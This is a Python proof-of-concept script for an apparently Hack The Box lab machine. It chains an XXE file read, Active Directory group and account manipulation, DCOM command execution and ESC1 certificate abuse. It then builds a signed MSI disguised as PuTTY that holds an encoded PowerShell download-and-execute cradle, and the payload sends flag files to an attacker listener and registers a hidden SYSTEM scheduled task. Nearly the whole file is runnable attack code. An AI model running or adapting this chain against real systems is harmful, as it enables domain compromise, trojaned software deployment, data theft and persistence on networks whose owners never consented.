#!/usr/bin/env python3
"""Scaffold (HTB) proof of concept.

The phases follow the chain in the order the exercise used them:

  recon     identify the directory services, the package portal and the
            deployment toolkit monitoring ports
  xxe       write an XML settings row to the monitoring endpoint and make the
            event service fetch an external DTD, which reads one file
  share     read the deployment share's control files through the same reader
  chain     perform the directory writes that move from the deployment account
            to an enabled user: attribute level permissions, distribution
            versus security groups, and the quarantine deny right
  member    self-add into the endpoint management group as that user
  dcom      run one command through MMC20.Application, because WinRM is refused
            by the quarantine deny right
  esc1      request a packaging certificate from an enrollee-supplied-subject
            template with a machine account
  forge     build the package the estate expects, embed an encoded payload,
            move the version above what is installed, and sign the result
  upload    put the signed package into the portal as the uploading role
  approve   approve it as the validating role, which stages it for the SYSTEM
            deployment service
  listener  serve the payload and record the heartbeats the install posts back
  report    print what the listener collected

Nothing here hardcodes a credential, a hash, a token or a flag. Every secret is
read from an environment variable or a command line option, and flag reads are
left to the operator through the payload served by `listener`.

One gate in this chain is not obvious and is recorded in `phase_forge`: the
deployment service ignores a package that would not change the installed
version, so the version in the property table has to move before the service
will touch the file.

Authorized lab use only.

Environment variables
---------------------
SCAFFOLD_PASS      password for --user (same as passing --pass)
SCAFFOLD_HASH      NT hash for --user, used instead of a password
SCAFFOLD_PFX       signing bundle produced by the `esc1` phase
SCAFFOLD_PFX_PASS  passphrase for that bundle
LHOST              address this script serves from, reachable by the target

Examples
--------
python3 scaffold-poc.py recon   --target 10.10.10.10
python3 scaffold-poc.py xxe     --target 10.10.10.10 --lhost 10.10.16.14 --file C:/Windows/win.ini
python3 scaffold-poc.py share   --target 10.10.10.10 --lhost 10.10.16.14
python3 scaffold-poc.py chain   --target 10.10.10.10 --user svc_deploy
python3 scaffold-poc.py member  --target 10.10.10.10 --user m.carter
python3 scaffold-poc.py dcom    --target 10.10.10.10 --user m.carter --cmd whoami
python3 scaffold-poc.py esc1    --target 10.10.10.10 --user 'DEVBOX$'
python3 scaffold-poc.py forge   --lhost 10.10.16.14 --product-code '{...}' --version 0.83.1.0
python3 scaffold-poc.py upload  --portal https://10.10.10.10 --user d.cooper --pkg ./pkg_signed.msi
python3 scaffold-poc.py approve --portal https://10.10.10.10 --user m.chen --id 9
python3 scaffold-poc.py listener --lhost 10.10.16.14 --port 8000
python3 scaffold-poc.py report
"""
from __future__ import annotations

import argparse
import base64
import http.server
import json
import os
import re
import socket
import socketserver
import subprocess
import sys
import threading
import time
import urllib.parse
import urllib.request
import uuid
import xml.sax.saxutils as sax

MSITOOLS = os.environ.get("MSITOOLS", "/usr/bin")
OSSLSIGNCODE = os.environ.get("OSSLSIGNCODE", "osslsigncode")
CERTIPY = os.environ.get("CERTIPY", "certipy")
HEARTBEAT_LOG = "scaffold-heartbeats.log"

DTD = """\
<!ENTITY % file SYSTEM "file:///{path}">
<!ENTITY % wrap "<!ENTITY &#37; send SYSTEM 'http://{lhost}:{lport}/leak?d=%file;'>">
%wrap;
%send;
"""
ROW_BODY = "<?xml version=\"1.0\"?><!DOCTYPE r SYSTEM \"http://{lhost}:{lport}/evil.dtd\"><r>{inner}</r>"

LEAKS: list[str] = []


# --------------------------------------------------------------------------- #
# small helpers
# --------------------------------------------------------------------------- #
def secret(args, name: str) -> str:
    """Resolve a secret from the command line or the environment, never a file."""
    value = getattr(args, name, None) or os.environ.get(f"SCAFFOLD_{name.upper()}")
    if not value:
        sys.exit(f"[-] missing {name}: pass --{name.replace('_', '-')} or set SCAFFOLD_{name.upper()}")
    return value


def sh(cmd: list[str], **kw) -> subprocess.CompletedProcess:
    printable = " ".join("<redacted>" if i and cmd[i - 1] in ("-pass", "-hashes", "-p") else c
                         for i, c in enumerate(cmd))
    print(f"    $ {printable}")
    return subprocess.run(cmd, text=True, **kw)


class Handler(http.server.BaseHTTPRequestHandler):
    """Serves the DTD and the payload, records leaks and heartbeats."""

    def log_message(self, *a):
        pass

    def _send(self, body: bytes, ctype: str = "application/octet-stream"):
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        path = self.path.split("?")[0]
        if path == "/evil.dtd":
            target = self.server.target_file          # type: ignore[attr-defined]
            print(f"[+] served the external DTD for {target}")
            return self._send(DTD.format(path=target, lhost=self.server.lhost,
                                         lport=self.server.server_port).encode(), "application/xml")
        if path == "/leak":
            if "?" in self.path:
                LEAKS.append(urllib.parse.unquote(self.path.split("?", 1)[1]))
                print("[+] leak received")
            return self._send(b"ok", "text/plain")
        print(f"[+] served the payload to {self.client_address[0]}")
        return self._send(self.server.payload.encode(), "text/plain")  # type: ignore[attr-defined]

    def do_POST(self):
        length = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(length).decode(errors="replace")
        with open(HEARTBEAT_LOG, "a") as fh:
            fh.write(body.strip() + "\n")
        print(f"[+] heartbeat from {self.client_address[0]} ({length} bytes, "
              f"agent {self.headers.get('User-Agent', 'none')[:40]})")
        return self._send(b"ok", "text/plain")


class Server(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


def serve(lhost: str, port: int, payload: str = "", target_file: str = "") -> Server:
    srv = Server(("0.0.0.0", port), Handler)
    srv.lhost, srv.payload, srv.target_file = lhost, payload, target_file  # type: ignore[attr-defined]
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def ldap_conn(target: str, domain: str, user: str, args):
    import ldap3
    from ldap3 import ALL, NTLM, Connection, Server as LdapServer

    password = os.environ.get("SCAFFOLD_HASH") or secret(args, "pass")
    return Connection(LdapServer(target, get_info=ALL), user=f"{domain}\\{user}",
                      password=password, authentication=NTLM, auto_bind=True)


def base_dn(domain: str) -> str:
    return ",".join(f"DC={p}" for p in domain.split("."))


def dn_of(conn, base: str, sam: str) -> str:
    conn.search(base, f"(sAMAccountName={sam})", attributes=["distinguishedName"])
    if not conn.entries:
        sys.exit(f"[-] {sam} not found")
    return str(conn.entries[0].distinguishedName)


# --------------------------------------------------------------------------- #
# phases
# --------------------------------------------------------------------------- #
def phase_recon(args):
    """The ports that define the engagement."""
    print(f"[*] target {args.target}, domain {args.domain}")
    for port, label in ((389, "LDAP / directory"), (445, "SMB"), (443, "package portal"),
                        (5985, "WinRM, present and refused for the restricted account"),
                        (9800, "deployment monitor: event service"),
                        (9801, "deployment monitor: OData")):
        try:
            with socket.create_connection((args.target, port), timeout=3):
                print(f"    {port:>5}  open    {label}")
        except Exception:
            print(f"    {port:>5}  closed  {label}")
    print("[i] this host's clock is hours away from the attacker's, so Kerberos needs a")
    print("    time shim (libfaketime) for every request that authenticates with a ticket")


def phase_xxe(args):
    """One file, read by making the event service parse an external DTD."""
    srv = serve(args.lhost, args.lport, target_file=args.file)
    mac = args.mac or ":".join(f"{(uuid.uuid4().int >> i) & 0xFF:02X}" for i in (0, 8, 16, 24, 32, 40))
    row = {"MacAddress": mac,
           "Settings": ROW_BODY.format(lhost=args.lhost, lport=args.lport,
                                       inner=sax.escape("<entry>scaffold</entry>"))}
    print("[*] writing the settings row for a fresh MAC address")
    try:
        req = urllib.request.Request(f"http://{args.target}:9801/Monitor/Computers",
                                     data=json.dumps(row).encode(),
                                     headers={"Content-Type": "application/json"}, method="POST")
        with urllib.request.urlopen(req, timeout=10) as r:
            print(f"[+] row written ({r.status})")
    except Exception as exc:
        print(f"[-] row write failed: {exc}")
    print("[*] asking the monitor for settings so the event service parses the row")
    try:
        urllib.request.urlopen(f"http://{args.target}:9800/Monitor/GetSettings?mac={mac}", timeout=20).read()
    except Exception as exc:
        print(f"[*] trigger answered {exc}, which is expected when the read happens server side")
    time.sleep(2)
    srv.shutdown()
    print("[i] internal entity expansion is refused on this host; an external DTD with a")
    print("    parameter entity is not. The reader cannot see user profiles or C:\\Software,")
    print("    and returns 400 once the leak URL grows past a few kilobytes")
    if args.decode:
        for item in LEAKS:
            print(item)


def phase_share(args):
    """The deployment share's control files are this estate's credential store."""
    for name in ("Bootstrap.ini", "CustomSettings.ini"):
        print(f"\n[*] reading Control/{name}")
        args.file = f"//dc/DeploymentShare$/Control/{name}"
        phase_xxe(args)
    print("\n[i] the bootstrap file names a deployment account that is expired, which")
    print("    looks like progress and is not. The settings file carries the live")
    print("    password next to a decoy one character away, and that password is")
    print("    reused by a helpdesk user and by a second service account")


def phase_chain(args):
    """Every step is a property write, not a membership change."""
    conn = ldap_conn(args.target, args.domain, args.user, args)
    base = base_dn(args.domain)

    print("[*] groupType on IT -> 0x80000002 (security): the identity operations group")
    print("    holds a WriteProperty ACE scoped to this attribute on this object")
    conn.modify(dn_of(conn, base, "IT"), {"groupType": [("MODIFY_REPLACE", [0x80000002])]})
    print(f"    {conn.result.get('description')}")

    print(f"[*] {args.user} self-add into the helpdesk group, which holds GenericWrite")
    print("    over the quarantined account")
    conn.modify(dn_of(conn, base, "Helpdesk operator"),
                {"member": [("MODIFY_ADD", [dn_of(conn, base, args.user)])]})
    print(f"    {conn.result.get('description')}")

    print("[*] groupType on Quarantined_Accounts -> 0x80000008 (distribution): a")
    print("    distribution group's SID is not placed in an access token, so the deny")
    print("    right bound to it stops matching")
    conn.modify(dn_of(conn, base, "Quarantined_Accounts"), {"groupType": [("MODIFY_REPLACE", [0x80000008])]})
    print(f"    {conn.result.get('description')}")

    conn.search(base, "(sAMAccountName=m.carter)",
                attributes=["distinguishedName", "userAccountControl", "description"])
    entry = conn.entries[0]
    uac = int(entry.userAccountControl.value)
    print(f"[*] clearing ACCOUNTDISABLE on m.carter ({uac} -> {uac & ~2})")
    conn.modify(str(entry.distinguishedName), {"userAccountControl": [("MODIFY_REPLACE", [uac & ~2])]})
    print(f"    {conn.result.get('description')}")
    print(f"[+] the password the helpdesk left in the description field: {entry.description.value}")
    print("[i] next: `member` as that account, then `dcom`")


def phase_member(args):
    """The IT group's AddSelf ACE is live once IT is a security group."""
    conn = ldap_conn(args.target, args.domain, args.user, args)
    base = base_dn(args.domain)
    ok = conn.modify(dn_of(conn, base, args.group),
                     {"member": [("MODIFY_ADD", [dn_of(conn, base, args.user)])]})
    print(f"[+] self-add into {args.group}: {ok} {conn.result.get('description')}")


def phase_dcom(args):
    """MMC20.Application reaches further than WinRM for a restricted account."""
    sh(["dcomexec.py", "-object", "MMC20", "-silentcommand",
        f"{args.domain}/{args.user}:{secret(args, 'pass')}@{args.target}", args.cmd])
    print("[i] this object returns no output, so make the command write to a channel you")
    print("    can read, such as `listener` on this host")


def phase_esc1(args):
    """An enrollee-supplied-subject template, enrolled from a machine account."""
    cmd = [CERTIPY, "req", "-u", f"{args.domain}\\{args.user}", "-target", args.target,
           "-ca", args.ca, "-template", args.template, "-upn", args.subject,
           "-dc-ip", args.target, "-out", args.out]
    if os.environ.get("SCAFFOLD_HASH"):
        cmd += ["-hashes", os.environ["SCAFFOLD_HASH"]]
    else:
        cmd += ["-p", secret(args, "pass")]
    sh(cmd, check=False)
    print(f"[+] convert the returned bundle if needed: certipy cert -pfx {args.out}.pfx -export -out signing.pfx")
    print("[i] the portal on this host matches the subject and the issuer as substrings,")
    print("    so a subject naming the packaging role is all the trust check needs")


def phase_forge(args):
    """Build the package the estate expects, then sign it.

    The deployment service ignores a package that would not change the installed
    version. Identity, display name and signature all passed validation while the
    version matched the installed product, and nothing happened for over an hour
    on two instances of the host. Moving ProductVersion one step up had the
    service fetch the payload within about two minutes.
    """
    pkg = args.pkg or "pkg_final.msi"
    script = f"IEX(New-Object Net.WebClient).DownloadString('http://{args.lhost}:{args.lport}/payload.ps1')"
    encoded = base64.b64encode(script.encode("utf-16-le")).decode()
    print("[*] payload as one encoded token: a nested `powershell -c \"...\"` command line")
    print("    is truncated at the inner quote, and the truncation is silent")
    sh(["msfvenom", "-p", "windows/x64/exec",
        f"CMD=powershell -nop -w hidden -ep bypass -EncodedCommand {encoded}",
        "-f", "msi", "-o", pkg], check=True)

    print("[*] identity: the product the estate is waiting for, version above installed")
    msibuild = os.path.join(MSITOOLS, "msibuild")
    sh([msibuild, pkg, "-q", f"UPDATE Property SET Value='{args.product_code}' WHERE Property='ProductCode'"])
    sh([msibuild, pkg, "-q", f"UPDATE Property SET Value='{args.product_name}' WHERE Property='ProductName'"])
    sh([msibuild, pkg, "-q", f"UPDATE Property SET Value='{args.version}' WHERE Property='ProductVersion'"])
    sh([msibuild, pkg, "-q", f"UPDATE Property SET Value='{args.manufacturer}' WHERE Property='Manufacturer'"])
    sh([msibuild, pkg, "-s", "Installation Database", args.manufacturer, "Intel;0",
        "{" + str(uuid.uuid4()).upper() + "}"])
    sh([os.path.join(MSITOOLS, "msiinfo"), "export", pkg, "Property"])

    dump = "/tmp/scaffold-payload.bin"
    print("[*] verify the embedded command survived, because the failure mode is silent")
    with open(dump, "wb") as fh:
        subprocess.run([os.path.join(MSITOOLS, "msiinfo"), "extract", pkg, "Binary.Payload"], stdout=fh)
    print(f"    {sum(b'EncodedCommand' in l for l in open(dump, 'rb'))} payload stream(s) carry a full command")

    signed = pkg.replace(".msi", "_signed.msi")
    sh([OSSLSIGNCODE, "sign", "-pkcs12", secret(args, "pfx"), "-pass", secret(args, "pfx_pass"),
        "-h", "sha256", "-n", args.name, "-i", args.manufacturer, "-in", pkg, "-out", signed])
    print(f"[+] signed package: {signed}")


def portal_session(args):
    try:
        import requests
        from requests_ntlm import HttpNtlmAuth
    except ImportError:
        sys.exit("[-] this phase needs requests and requests_ntlm (pip install requests requests-ntlm)")
    session = requests.Session()
    session.verify = False
    return session, HttpNtlmAuth(f"{args.domain}\\{args.user}", secret(args, "pass")), requests


def phase_upload(args):
    session, auth, _ = portal_session(args)
    with open(args.pkg, "rb") as fh:
        r = session.post(f"{args.portal}/Package/Upload", auth=auth,
                         files={"file": (os.path.basename(args.pkg), fh, "application/octet-stream")})
    print(f"[+] upload answered {r.status_code}; read the package list for the new id")
    print("[i] the portal re-signs nothing: it stores the file, computes its hash and stages")
    print("    it outside the deployment share under a generated name")


def phase_approve(args):
    session, auth, _ = portal_session(args)
    page = session.get(f"{args.portal}/Validation/Review/{args.id}", auth=auth).text
    token = re.search(r'name="__RequestVerificationToken"[^>]*value="([^"]+)"', page)
    data = {"__RequestVerificationToken": token.group(1) if token else "",
            "SignatureValid": "true", "HashValid": "true",
            "MetadataValid": "true", "IdentityValid": "true"}
    r = session.post(f"{args.portal}/Validation/Approve/{args.id}", auth=auth, data=data,
                     allow_redirects=False)
    print(f"[+] approve answered {r.status_code} -> {r.headers.get('Location')}")
    print("[i] approval moves the file out of Incoming into the directory the SYSTEM")
    print("    service watches, and it ignores a package whose version does not move")


PAYLOAD = r"""$report = New-Object System.Collections.ArrayList
[void]$report.Add("worker: " + (whoami) + " @ " + $env:COMPUTERNAME)
foreach ($f in @("C:\Users\Administrator\Desktop\root.txt", "C:\Users\Public\Desktop\user.txt")) {
  if (Test-Path $f) { [void]$report.Add($f + " :: " + (Get-Content $f -Raw).Trim()) }
}
try { Invoke-WebRequest -Uri "http://__LHOST__:__LPORT__/flags" -Method POST -Body ($report -join "`n") -UseBasicParsing -TimeoutSec 60 | Out-Null } catch { }
# leave readable copies and repeat from a SYSTEM task, because the service runs once
try { $report -join "`n" | Out-File "C:\Windows\Temp\report.txt" -Encoding ascii -Force
      icacls "C:\Windows\Temp\report.txt" /grant "Everyone:(R)" | Out-Null } catch { }
try {
  $self = $MyInvocation.MyCommand.Path
  if ($self) {
    Copy-Item $self "C:\Windows\Temp\report.ps1" -Force
    $action = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-nop -w hidden -ep bypass -f C:\Windows\Temp\report.ps1"
    $trigger = New-ScheduledTaskTrigger -Once -At (Get-Date) -RepetitionInterval (New-TimeSpan -Minutes 2)
    Register-ScheduledTask -TaskName "Worker Report" -Action $action -Trigger $trigger -User "SYSTEM" -Force | Out-Null
  }
} catch { }
"""


def phase_listener(args):
    """Serve the payload the install fetches, and record what it reports."""
    body = PAYLOAD.replace("__LHOST__", args.lhost).replace("__LPORT__", str(args.lport))
    serve(args.lhost, args.lport, payload=body)
    print(f"[+] listening on {args.lport}; the service fetches /payload.ps1")
    print("[i] a fetch from the target address is the signal that the package was claimed,")
    print("    because nothing else on the host requests that path")
    try:
        while True:
            time.sleep(5)
    except KeyboardInterrupt:
        print("\n[*] heartbeats in", HEARTBEAT_LOG)


def phase_report(args):
    if os.path.exists(HEARTBEAT_LOG):
        print(open(HEARTBEAT_LOG).read().strip())
    else:
        print("[-] no heartbeats recorded yet")


# --------------------------------------------------------------------------- #
def main():
    ap = argparse.ArgumentParser(description="Scaffold (HTB) proof of concept, authorized lab use only")
    ap.add_argument("phase", choices=["recon", "xxe", "share", "chain", "member", "dcom",
                                      "esc1", "forge", "upload", "approve", "listener", "report"])
    ap.add_argument("--target", default="10.10.10.10")
    ap.add_argument("--domain", default="scaffold.htb")
    ap.add_argument("--lhost", default=os.environ.get("LHOST", "10.10.16.14"))
    ap.add_argument("--lport", type=int, default=8000)
    ap.add_argument("--user")
    ap.add_argument("--pass", dest="pass", default=None)
    ap.add_argument("--group", default="Endpoint Remote Management")
    ap.add_argument("--file", default="C:/Windows/win.ini")
    ap.add_argument("--mac")
    ap.add_argument("--decode", action="store_true")
    ap.add_argument("--cmd", default="cmd /c whoami")
    ap.add_argument("--ca", default="scaffold-DC-CA")
    ap.add_argument("--template", default="PackagingCodeSigning")
    ap.add_argument("--subject", default="CN=Package_Developers")
    ap.add_argument("--out", default="devbox")
    ap.add_argument("--pkg", default=None)
    ap.add_argument("--portal", default="https://portal.scaffold.htb")
    ap.add_argument("--id", default="0")
    ap.add_argument("--product-code", default="{00000000-0000-0000-0000-000000000000}")
    ap.add_argument("--product-name", default="PuTTY release 0.83 (64-bit)")
    ap.add_argument("--version", default="0.83.1.0")
    ap.add_argument("--manufacturer", default="Simon Tatham")
    ap.add_argument("--name", default="Package Developer")
    ap.add_argument("--pfx", default=None)
    ap.add_argument("--pfx-pass", default=None)
    args = ap.parse_args()

    {"recon": phase_recon, "xxe": phase_xxe, "share": phase_share, "chain": phase_chain,
     "member": phase_member, "dcom": phase_dcom, "esc1": phase_esc1, "forge": phase_forge,
     "upload": phase_upload, "approve": phase_approve, "listener": phase_listener,
     "report": phase_report}[args.phase](args)


if __name__ == "__main__":
    main()
